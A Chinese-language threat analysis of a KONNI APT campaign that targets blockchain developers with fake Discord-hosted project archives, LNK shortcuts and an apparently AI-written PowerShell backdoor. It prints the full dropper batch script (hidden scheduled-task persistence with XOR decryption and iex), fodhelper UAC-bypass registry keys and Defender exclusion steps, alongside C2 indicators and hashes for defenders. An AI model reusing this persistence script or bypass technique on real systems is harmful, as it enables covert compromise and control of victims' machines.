# [APT] Konni APT Discord假项目ZIP含PDF与LNK诱双击释放PowerShell后门

* **攻击类型**：APT 供应链与开发者社工投毒（Discord 托管区块链假项目压缩包 + PDF 诱饵叠加 LNK 快捷方式 + 单字节 XOR 内嵌 DOCX 掩护与 CAB 多组件释放 + AI 生成特征 PowerShell 后门）
* **活跃时间与地区**：2025 年 10 月（早期多脚本变体）至 2026 年 1 月（Check Point Research 2026-01-22 公开披露；关联韩国区块链周 KBW 首尔定向样本捕获于 2026-10-11） · 亚太地区为主，覆盖韩国、日本、澳大利亚及印度的区块链/加密项目软件开发者与工程团队 · Check Point 披露 31 组关联样本 SHA-256（5 个 ZIP、7 个 LNK、2 个 CAB、14 个脚本、3 个 PE 可执行文件）、6 个 C2 域名与 5 个 IP
* **涉事软件与样本**：
  * **攻击组织与家族**：朝鲜关联 APT 组织 KONNI（自 2014 年起活跃，历史使用 `Avinash_CV.lnk`、`start.vbs` + `simi.bat` 等组件，本次采用具备明显 LLM/AI 生成特征的模块化 PowerShell 后门）
  * **投递载体与诱饵文件**：Discord 托管下载链接（`cdn.discordapp.com`）分发 `Credential_Verification_System.zip` 等压缩包，内含诱饵文档 `Summary.pdf`（主题如「Blockchain Credential Verification Platform」或「AI trading bot for Windows PC」）与恶意快捷方式 `Credential Verification System.docx.lnk`；运行后释放掩护文档 `CrEdEntIaL VerIfIcAtion SySTEm.doCx` 与内嵌压缩包 `KBm.cab`
  * **核心载荷与驻留组件**：`KBm.cab` 内含批处理脚本 `WZNwE.bat`、`mKIftBn.bat`、PowerShell 后门 `zVJs.ps1`（经单字节密钥 `Q` XOR 加密存储，工作目录 `C:\ProgramData\VljE\`）及 32 位 UAC 绕过工具 `rKXujm.exe`（早期变体使用 `start.vbs`、`simi.bat`、`schedule1.bat`、`OneDriveUpdate.ps1`、`uc.exe` 及 `OneDriveUpdater.exe`）；在高权限下部署合法远控工具 `SimpleHelp`
  * **C2 基础设施**：`filetrasfer.wuaze[.]com`、`goldenftp.rf[.]gd`、`plaza.xo[.]je`、`gabber.42web[.]io`、`humimianserver.kesug[.]com`、`drone.ct[.]ws`；IP `46.4.112[.]56`、`192.144.34[.]77`、`192.144.34[.]40`、`34.203.111[.]164`、`223.16.184[.]105`
  * **披露关键哈希（SHA-256）**：ZIP `c79ef37866b2dff0afb9ca07b4a7c381ba0b201341f969269971398b69ade5d5`、`c040756802a217abf077b2f14effb1ed68e36165fde660fef8ff0cfa2856f25d` 等 5 枚；LNK `39fdff2ea1a5e2b6151eccc89ca6d2df33b64e09145768442cec93a578f1760c` 等 7 枚；CAB `de75afa15029283154cf379bc9bb7459cbcd548ff9d11efe24eb2fde7552af07`、`8647209127d998774179aa889d2fcc664153d73557e2cca5f29c261c48dd8772`；PE `f8e86693916be2178b948418228d116a8f73c7856e11c1f4470b8c413268c6c8` 等 3 枚
  * **关联本地样本（SHA-256）**：`805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094`（`SANC_Nine_KBW_Seoul_backdoor_decrypted.ps1`，`Konni-KBWSeoul-Backdoor-PS1`），归档于 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（借 Discord 投放区块链开发项目压缩包）

* **行为序列与强迫交互**：
  1. KONNI 将攻击重心从传统韩国政要转向亚太（日本、澳大利亚、印度）具备区块链资源、API 凭据及加密钱包访问权限的软件开发者与工程团队。
  2. 攻击者通过不明引流渠道向目标开发者发送托管在 Discord CDN（`cdn.discordapp.com`）的项目下载链接，下载名为 `Credential_Verification_System.zip` 等伪装正规技术立项资料的 ZIP 压缩包。
  3. 压缩包附带的文档以严谨商业/技术规格书呈现，涵盖项目架构、技术栈（Polygon、Solidity + Hardhat、Next.js + Wagmi + Tailwind CSS、IPFS Pinata、Vercel、Alchemy/Infura）、功能需求（BTC/ETH 实时行情与现货/合约交易机器人、Binance/Coinbase API 对接、EMA/RSI 信号、每笔最大 2% 仓位风控）及 3 个月研发路线图与交付里程碑，诱导工程师误以为是真实的开发外包或协作项目。
* **真实诱骗原话 / 界面文案**：

> **【区块链诱饵需求文档原文（报告原图实录）】**
> * `"Requirements — Project Overview: - Build an AI trading bot for Windows PC - Trades BTC and ETH (spot/futures) - Focused on live price tracking, automated signals, and execution - GUI-based interface for easy monitoring"`（需求文档——项目概述：为 Windows PC 构建 AI 交易机器人；交易 BTC 与 ETH 现货/合约；聚焦实时价格追踪、自动信号与执行；配备便于监控的 GUI 界面。）
> * `"Blockchain Credential Verification Platform — A trusted way for companies to issue and verify digital credentials on-chain. Project Summary: Companies and organizations struggle to prove the authenticity of digital certificates, employee training badges, and compliance records..."`（区块链凭证核验平台——企业链上签发与核验数字凭证的可信方案。项目摘要：各类机构难以证明数字证书、员工培训徽章及合规记录的真实性……）

![阶段 1 实景（报告原图）：KONNI 针对区块链开发者的 AI 交易机器人需求书与链上凭证核验平台立项诱饵文档](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_8b0dad88.png)

#### 阶段 2：诱导解压与误触（PDF 与伪装成 DOCX 的 LNK 并置诱导双击）

* **行为序列与强迫交互**：
  1. 受害者下载并解压 `Credential_Verification_System.zip` 后，目录中仅有两个文件：技术概要 `Summary.pdf` 与名为 `Credential Verification System.docx.lnk` 的 Windows 快捷方式。
  2. 由于 Windows 资源管理器默认隐藏 `.lnk` 扩展名，该快捷方式在界面上呈现出 `Credential Verification System.docx` 的文档外观，诱导开发者在看完或准备查看概要后双击打开详细方案。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体弹窗文案（诱骗完全依赖文件名双扩展名伪装 `Credential Verification System.docx.lnk` 与同包 `Summary.pdf` 的项目上下文配套）。

![阶段 2 实景（报告原图）：KONNI 从 Discord ZIP、Summary.pdf 与 .docx.lnk 到 CAB 释放及 C2 通信的完整感染链图谱](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_fc1fc6d2.png)

#### 阶段 3：端内强迫交互与静默释放（前台弹出真实 DOCX 掩护，后台解包 CAB 并设每小时计划任务）

* **行为序列与强迫交互**：
  1. 受害者双击 `Credential Verification System.docx.lnk` 后，LNK 内嵌的 PowerShell 加载器启动并从自身解码（单字节 XOR）出两个文件：诱饵文档 `CrEdEntIaL VerIfIcAtion SySTEm.doCx` 与压缩归档 `KBm.cab`。
  2. 加载器立即在前台打开 `CrEdEntIaL VerIfIcAtion SySTEm.doCx` 以分散开发者注意力，使其确信只是打开了正常的需求文档。
  3. 与此同时，后台解压 `KBm.cab`，释放出 PowerShell 后门 `zVJs.ps1`、两个批处理文件（`WZNwE.bat` 与 `mKIftBn.bat`）以及 UAC 绕过可执行文件 `rKXujm.exe`，并立即运行第一阶段批处理 `WZNwE.bat`。
  4. `WZNwE.bat` 在 `C:\ProgramData\` 下新建工作目录 `C:\ProgramData\VljE\`，移入 `zVJs.ps1` 与 `mKIftBn.bat`，注册伪装成合法 OneDrive 任务的每小时计划任务 `"OneDrive Startup Task-S-1-5-21-3315426051-1901789636-3309192473-4545"`（以单字节密钥 `Q` 内存 XOR 解密执行 `zVJs.ps1`），随后执行自删除（`del "%~f0"&exit /b`）清除取证痕迹。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的对话话术（用户前台仅见正常打开的 `CrEdEntIaL VerIfIcAtion SySTEm.doCx` 需求文档，无异常界面提示）。

#### 阶段 4：反分析探测、UAC 提权与 AI 风格 PowerShell 后门驻留控机

* **行为序列与强迫交互**：
  1. `zVJs.ps1` 运行后首先开展环境与用户交互核验：检查主机硬件阈值，扫描 IDA、Wireshark、Procmon 等分析/抓包工具进程，并**监测鼠标点击次数**（未达最低点击阈值或命中分析工具即立即自退）。
  2. 通过检测后，创建全局互斥体 `Global\SysInfoProject_f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61` 防止多开，读取 WMI 主板序列号与系统 UUID 拼接后计算 SHA-256 并截取前 16 位十六进制字符，再追加硬编码活动标识构成受害主机唯一 ID。
  3. 后门依据当前权限分三级推进：
     * **普通用户（User）**：劫持 `HKCU\Software\Classes\.thm\Shell\Open\command` 与 `HKCU\Software\Classes\ms-settings\CurVer`，利用系统自动提权程序 `fodhelper.exe` 触发无弹窗 UAC 绕过，运行 32 位工具 `rKXujm.exe` 将 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` 置为 `0`（关闭管理员 UAC 提示），随后转入管理员流程。
     * **管理员（Admin）**：清理 UAC 绕过工具，为 `C:\ProgramData` 添加 Windows Defender 排除目录，并执行 `mKIftBn.bat` 将计划任务替换为高权限持久化任务。
     * **系统权限（System）**：部署合法远程监控管理（RMM）工具 `SimpleHelp`，建立长期交互式远程访问。
  4. **JS 挑战模拟与 C2 任务轮询**：由于 C2 站点（如 `filetrasfer.wuaze[.]com`）前端部署了基于客户端 AES 的反机器人拦截门（下发 `__test` 会话 Cookie），后门直接下载站点内嵌 JS 逻辑并编程解密密文提取合法 `__test` Cookie，随后按随机抖动间隔向 PHP C2 端发送主机 ID、权限级别、内网 IPv4 与用户名，并将下发的 PowerShell 任务转为脚本块异步执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的诱骗文案（后门源码内部可见典型 AI/LLM 辅助编写的说明注释 `"This script ensures that only one instance of this UUID-based project runs at a time. It sends system info via HTTP GET every 13 minutes."` 与 `"# <-- your permanent project UUID"`）。

![阶段 4 实景（报告原图）：KONNI 采用算术表达式动态拼接字符的强混淆 PowerShell 后门脚本代码](../assets/report_screenshots/p5_apt/research-checkpoint-com-fc08b18747_4a5a26ac.png)

---

### 真实样本静态逆向与代码对抗特征

* **一阶段批处理释放与计划任务持久化脚本（Check Point 报告原文披露）**：
  ```bat
  @echo off
  mkdir "C:\ProgramData\VljE"
  move "C:\ProgramData\zVJs.ps1" C:\ProgramData\VljE\
  move "C:\ProgramData\mKIftBn.bat" C:\ProgramData\VljE\
  schtasks /create /sc hourly /mo 1 /tn "OneDrive Startup Task-S-1-5-21-3315426051-1901789636-3309192473-4545" /tr "cmd /c powershell -w h $d=[IO.File]::ReadAllBytes(\"C:\ProgramData\VljE\zVJs.ps1\");$b=[Text.Encoding]::UTF8.GetBytes(\"Q\");for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$b[$i%%$b.Length]};$c=[Text.Encoding]::UTF8.GetString($d);iex $c" /rl limited /ru "%username%" /f
  timeout -t 3 /nobreak
  "C:\ProgramData\OneDriveUpdater.exe"
  del "%~f0"&exit /b
  ```
* **算术字符编码混淆与 AI 生成代码指纹（Check Point 报告）**：
  * 混淆后的外层脚本将所有字符串拆解为整数字面量加减运算 `[char](.)` 拼接为字符字典变量，最终由下标切片重组后通过 `IEX` 执行。
  * 解混淆后的 PowerShell 后门具备极度工整的工程化模块结构、前置功能摘要注释（`"This script ensures that only one instance of this UUID-based project runs at a time. It sends system info via HTTP GET every 13 minutes."`）以及典型的 LLM 提示占位符注释（`"# <-- your permanent project UUID"`）。
  * 硬编码项目互斥体：`Global\SysInfoProject_f7d77a6d-36e0-4fcb-bae7-5f4b3b723f61`。
  * 历史同源对比：2025 年 10 月早期变体使用 `start.vbs` 拉起 `simi.bat`、`schedule1.bat`、`OneDriveUpdate.ps1`、`uc.exe` 与 `OneDriveUpdater.exe`（64 位下载执行 `SimpleHelp` 客户端），与 2024 年 12 月 KONNI `start.vbs` 代码结构高度一致。
* **关联本地同源实样深度验证（`SANC_Nine_KBW_Seoul_backdoor_decrypted.ps1`，`805e6e6c...`，`44,185` B）**：
  * 2026-10-11 捕获的韩国区块链周（KBW Seoul）定向完整解密 PowerShell 远控后门，印证 KONNI 对加密/Web3 领域持续聚焦的模块化工程架构：
  * **反沙箱与反调试自退**：入口调用 `Invoke-EnvironmentCheck -Quiet`，若 `IsEnvironmentSuspicious` 为真即刻 `Exit`；内置检测 `vmwaretray`、`vboxservice`、`vboxtray` 及 `x64dbg`、`ollydbg`、`ida`、`dnspy` 等分析进程。
  * **单实例与出口探测**：通过 `Global` 互斥体锁定单实例，请求 `https://api.ipify.org` 与 `https://checkip.amazonaws.com` 获取出口 IP。
  * **抖动心跳与任务循环**：配置 `$sSleepSecs = 120` 与 `$sSleepJitter = 20`（`120±20` 秒抖动休眠），维护 `$global:gServerURL`、`$script:sAuthToken`、`$script:sCookieValue` 状态机，并经 `Invoke-Login` / `Process-TaskCommands` 接收交互式控机与窃密指令（本地实样 `$global:gServerURL` 字段初始化为空串待配置）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Check Point Research: KONNI Targets Developers With AI Backdoors](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware)
* **真实下载样本**：
  * [MalwareBazaar: 805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094](https://bazaar.abuse.ch/sample/805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094/) | SHA-256: `805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094` (`SANC_Nine_KBW_Seoul_backdoor_decrypted.ps1`, `Konni-KBWSeoul-Backdoor-PS1`) | 本地归档: `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e_805e6e6c170e6a35e062ea85d1a5f63b3b022359d27fa55537a54eb376db8094.zip` ; `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Konni-KBWSeoul-Backdoor-PS1_805e6e6c170e6a35.ps1`
